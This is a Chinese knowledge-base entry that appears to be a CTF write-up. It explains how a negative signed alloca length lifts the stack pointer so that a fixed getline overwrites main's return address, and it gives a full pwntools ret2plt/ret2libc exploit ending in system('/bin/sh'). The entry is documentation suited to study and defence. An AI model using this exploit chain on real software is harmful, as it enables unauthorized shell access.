---
id: binary-pwn-stack-signed-alloca-negative-esp-lift-tbuf-overwrite-return-rop
title: 有符号 alloca 传负数：sub esp, eax 反向抬栈 0x70，message 的局部 t_buf 落到 main 的 ebp-0xC 上，getline(&t_buf, 0x40) 写穿 saved ebp 与 main 返回地址（0x10 padding，恰好不碰 canary），ret2plt printf(got['printf']) 泄 libc 后回 entry 二次触发 system('/bin/sh')
type: scenario
domain: binary
path: binary/pwn/stack
technique: signed-alloca-negative-esp-lift-local-buffer-overwrite-return-rop
tags:
- pwn
- stack-overflow
- alloca
- signed-integer
- rop
- ret2plt
- ret2libc
- canary-bypass
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1485
  verified_at: '2026-12-21T18:31:22+08:00'
  notes: 已对照原文全文及 10 张图核对：有符号 alloca 负值使 sub esp 反向抬栈 0x70、message 帧重定位致 t_buf=main ebp-0xC、0x10 padding 覆盖返回地址且止于 canary 前一字节、ret2plt printf 泄 libc 后回 entry 二次触发 system('/bin/sh') 均与原文伪代码/gdb/exp 一致；dedup 与 64 位 alloca 回绕卡机制不同，覆盖理由成立；原文未给受影响版本
url: /docs/binary/pwn/stack/binary-pwn-stack-signed-alloca-negative-esp-lift-tbuf-overwrite-return-rop/
draft: false
kb_aliases:
- alloca 负数抬栈
- alloca 负值 sub esp 反向
- 有符号 alloca 栈溢出
- alloca 参数为负
- sub esp, eax 负数
- 抬栈覆盖返回地址
- 32 位 alloca 负长度栈溢出
---

## 一句话结论

32 位程序用有符号 `int num` 算 `alloca(0x10 * ((num + 30) / 0x10u))`，而 alloca 在汇编上是 `sub esp, eax`、不检查符号：输入负数（原文 -140）时 eax 回绕成 0xFFFFFF90，`sub esp, eax` 等于把 esp 反向抬高 0x70；于是随后 `message(buf, num)` 的栈帧整体上移，其局部缓冲区 `t_buf`（[ebp-4Ch]）落到 main 的 `ebp-0xC` 上，`getline(&t_buf, 0x40)` 的 0x40 字节写入正好盖住 main 的 saved ebp 与返回地址（payload 0x10 字节 padding 即到返回地址），且早在 canary 之前收住不破坏栈 cookie —— 覆盖返回地址后走常规 ret2plt：`printf(got['printf'])` 泄 libc，再 `ret` 到程序入口二次触发，`system('/bin/sh')`。

## 原理

- **main 的逻辑**（原文 IDA 伪代码）：

  ```c
  int __cdecl main(int argc, const char **argv, const char **envp) {
      int num_;
      void *buffer;
      char v6;      // [esp+17h] [ebp-11h]
      int num;      // [esp+18h] [ebp-10h]
      int addr;     // [esp+1Ch] [ebp-Ch]
      printf("Hello, I'm Nao.\nGive me your cheering messages :)\n\nMessage Length >> ");
      num_ = getint();
      num = num_;
      buffer = alloca(0x10 * ((num_ + 30) / 0x10u));
      addr = 0x10 * (&v6 >> 4);
      return message(0x10 * (&v6 >> 4), num_);
  }
  ```

- **alloca 的汇编就是 `sub esp, eax`**（原文反汇编）：

  ```asm
  mov  eax, [ebp+num]
  lea  edx, [eax+0Fh]      ; edx = num + 0xf
  mov  eax, 10h
  sub  eax, 1              ; eax = 0xf
  add  eax, edx            ; eax = num + 30
  mov  ecx, 10h
  mov  edx, 0
  div  ecx                 ; (num + 30) / 0x10u（无符号除法）
  imul eax, 10h            ; eax = 0x10 * ((num + 30) / 0x10u)
  sub  esp, eax            ; ← alloca：等于 esp -= eax
  ```

  `num` 是 `int`（有符号）。输入负数时 `(num + 30)` 按无符号除法算出很大的商再乘 0x10，回绕成一个"看起来是负数、实为大无符号"的 eax：num=-140 → num+30=0xFFFFFF92 → /0x10=0x0FFFFFF9 → ×0x10=0xFFFFFF90。`sub esp, 0xFFFFFF90` 在 32 位模运算下等于 `esp += 0x70`，**栈指针朝高地址（栈底/返回地址方向）移动**。原文 gdb 在 0x0804860E（sub esp, eax）下断：sub 前 ESP=0xff907640、EBP=0xff907668；sub 后 ESP=0xff9076b0（抬高 0x70）。
- **message 的局部缓冲区被 relocate 到上层栈帧**：

  ```c
  unsigned int __cdecl message(int buf, int n) {
      char t_buf;        // [esp+1Ch] [ebp-4Ch]
      unsigned int v4;   // [esp+5Ch] [ebp-Ch]   ← canary（gs:0x14）
      v4 = __readgsdword(0x14u);
      printf("Message >> ");
      getline(buf, n);                 // 内部是 fgets(buf, n, ...)
      printf("\nOops! I forgot to ask your name...\nCan you tell me your name?\nName >> ");
      getline(&t_buf, 0x40);
      printf("\nThank you %s!\nMessage : %s\n", &t_buf, buf);
      return __readgsdword(0x14u) ^ v4;
  }
  ```

  - 第一个 `getline(buf, n)` 传的是用户输入的负数长度；`fgets` 开头 `if (a2 <= 0) return 0;`（原文图：`v3 = a2; if (a2 <= 0) return 0`）→ 直接返回，不读输入，这条路走不通；
  - 第二条路 `getline(&t_buf, 0x40)` 是固定 0x40 字节读进 `message` 自己的局部 `t_buf`。esp 被抬高 0x70 后，`call message` 的栈帧整体上移：按原文 gdb 数值来算，`ebp_msg` = main 的 ebp + 0x40，`t_buf = ebp_msg - 0x4C = ebp_main - 0xC` —— 比 main 自己的局部变量还高，直接压在 [ebp_main]（saved ebp）与 [ebp_main+4]（main 的返回地址）下面；
  - 因此 `getline(&t_buf, 0x40)` 写 0x40 字节（fgets 最多 0x3F 字符 + NUL）就覆盖了 main 的 saved ebp（t_buf+0xC 起 4 字节）和**返回地址（t_buf+0x10 起 4 字节）**；canary 实际位于 ebp_msg-0xC = ebp_main+0x34，写入最远到 t_buf+0x3F = ebp_main+0x33，**恰好在 canary 前一字节收手**，`__readgsdword(0x14u) ^ v4` 校验通过。这和原文说"只能往 t_buf 写，但 esp 往栈底移时它也跟着移，通过它也可以写返回地址"一致。
- **为什么 padding 是 0x10**：t_buf = ebp_main - 0xC，main 的返回地址在 ebp_main+4，差值 0x10 → `payload = "a"*0x10 + 返回地址 + ...`。原文建议先输一个小负数（如 -32）动态调试粗算，再用 pwntools `cyclic` 精确确定偏移。
- **ROP**：`message` 正常返回到 main 后，main `leave; ret`（saved ebp 被 'a' 覆盖为 0x61616161 但本链不用 ebp）→ 弹出被覆盖的 main 返回地址 → 走标准 32 位 ret2plt 两步：第一次 `printf(got['printf'])` 打印 printf 的真实地址算 libc 基址、返回地址填程序 entry 重新跑 main；第二次把返回地址换成 `system`、参数换成 `"/bin/sh"`。

## 触发条件

- 32 位（i386）程序，用有符号整数作为 `alloca` 的大小，且 alloca 编译为 `sub esp, eax`（或同类没有范围校验的栈调整）；
- 存在可被用户控制、在 alloca 之后调用、且往栈上局部缓冲区写入的函数（本例 `message` 的 `getline(&t_buf, 0x40)`），写入不越界检测；
- 程序有栈 canary 也不影响，"抬栈后的帧布局"使写入刚好停在 canary 之前；
- 程序非 PIE（或已泄基址）并有 ret2plt / ret2libc 所需的 PLT、GOT 与可再次进入的入口。

## 利用步骤

1. 读 main：`num = getint(); alloca(0x10 * ((num + 30) / 0x10u)); message(buf, num);`，确认 num 是有符号 int、alloca 参数不受限。
2. 确认 `sub esp, eax` 后 esp 抬升：在 `sub esp, eax` 处下断（原文 0x0804860E），输入 -140，观察 sub 后 ESP 从 0xff907640 变为 0xff9076b0（+0x70）。
3. 确认 `message` 里的 `getline(buf, n)` 因 n<0 被 fgets 的 `if (n <= 0) return 0` 拦截，改走向 `getline(&t_buf, 0x40)` 的写。
4. 用 cyclic / gdb 定出 t_buf 到 main 返回地址的偏移 0x10（本例 t_buf=ebp-0xC、返回地址=ebp+4）。
5. 第一轮 payload：`"a"*0x10 + p32(printf) + p32(entry) + p32(got['printf'])`，在 `Name >> ` 后发送；读出 printf 地址算 libc_base，得到 `system` 与 `"/bin/sh"`。
6. 第二轮（程序已被 ret 回 entry 重跑）：同样 -140、同样 0x10 padding，`"a"*0x10 + p32(system) + p32(entry) + p32(sh)`，得到 shell。

## PoC

原文 exp（32 位 libc-2.23；二进制名与路径为占位）：

```python
from pwn import *

context.log_level = 'debug'
context.terminal = ['tmux', 'splitw', '-v']
r = process("./pwn")                 # 原文的题目二进制
binary = ELF('./pwn')
libc = ELF('/lib/i386-linux-gnu/libc-2.23.so')

r.recvuntil("Length >> ")
r.sendline("-140")                   # 负数让 alloca 反向抬栈
r.recvuntil("Name >> ")

payload  = "a" * 0x10                # padding：t_buf(ebp-0xC) -> main 返回地址(ebp+4)
payload += p32(binary.symbols['printf'])   # ret 到 printf@plt
payload += p32(binary.entry)               # printf 返回后回到程序入口重跑
payload += p32(binary.got['printf'])       # printf 的第 1 个参数：打印 got['printf']
r.sendline(payload)

r.recvuntil("Message :")
r.recv(1); r.recv(1)
printf_addr = u32(r.recv(4))
libc_base = printf_addr - libc.symbols['printf']
sh = libc_base + libc.search("/bin/sh\x00").next()   # py2 写法
system = libc_base + libc.symbols['system']

r.recvuntil("Length >> ")
r.sendline("-140")
r.recvuntil("Name >> ")
payload  = "a" * 0x10
payload += p32(system)
payload += p32(binary.entry)
payload += p32(sh)                   # system 的参数
r.sendline(payload)

r.interactive()
```

关键栈帧推导（结合原文 gdb 数据）：sub 后 `ESP = 0xff9076b0 = EBP_main + 0x48`；`call message` 压返回地址到 `EBP_main+0x44`，`push ebp; mov ebp, esp` 后 `ebp_msg = EBP_main+0x40`；`t_buf = ebp_msg - 0x4C = EBP_main - 0xC`，canary（[ebp-0xC]）= `EBP_main+0x34`，`getline(&t_buf, 0x40)` 最多写到 `EBP_main+0x33`。

## 变体与关联

- 同族思路：alloca 大小回绕（正数加法溢出成小值）→ [[binary-pwn-stack-alloca-int-wrap-huge-read-stack-overflow-rop]]；alloca 按 ~4n 分配却写 8n 字节 → [[ctf-pwn-factory-stack-alloc-4n-write-8n-overflow-rop]]；alloca 随机挪栈致栈布局不稳定 → [[ctf-pwn-fmtstr-bss-alloca-brute-pointer-chain-indirect-write]]。
- 也可视作「有符号长度当分配/移动量」的一类：与 [[binary-pwn-signed-int-add-overflow-negative-check-bypass]]（有符号整数溢出绕过检查）同类根因，区别是这里直接利用 `sub esp, eax` 把栈指针反向移动。
- 变体：num 取不同负值可把 esp 抬到不同高度（偏移随之变化，用 cyclic 重算）；若有 PIE/ASLR 则先泄基址；第二次触发可换 one_gadget 或 ret2dlresolve。
- 边界：`num` 若为无符号或 alloca 参数做了范围检查、或 `message` 内没有可控栈写（或写入越过 canary）则本链不成立。

## 检测与防御

- 代码审计：看到 `alloca(...)` / VLA 用有符号长度，警惕 `sub esp, eax` 这类直接栈调整；对 alloca 参数做 `size > 0 && size <= CAP` 的显式校验。
- 编译器：`-fstack-protector-strong` 只保护覆盖 canary 的情况，不能防"帧被 relocate 后恰好停在校验前"；关键还是输入校验与最小权限。
- 检测（pwn 题/CTF 场景）：输入中出现大负数长度（如 -140、-32）引发栈指针反向；`num <= 0` 时仍继续走入后续读入路径。
- 通用加固：开启 PIE + Full RELRO + ASLR 增加 ret2plt 难度；不要用 alloca 处理不可信长度。
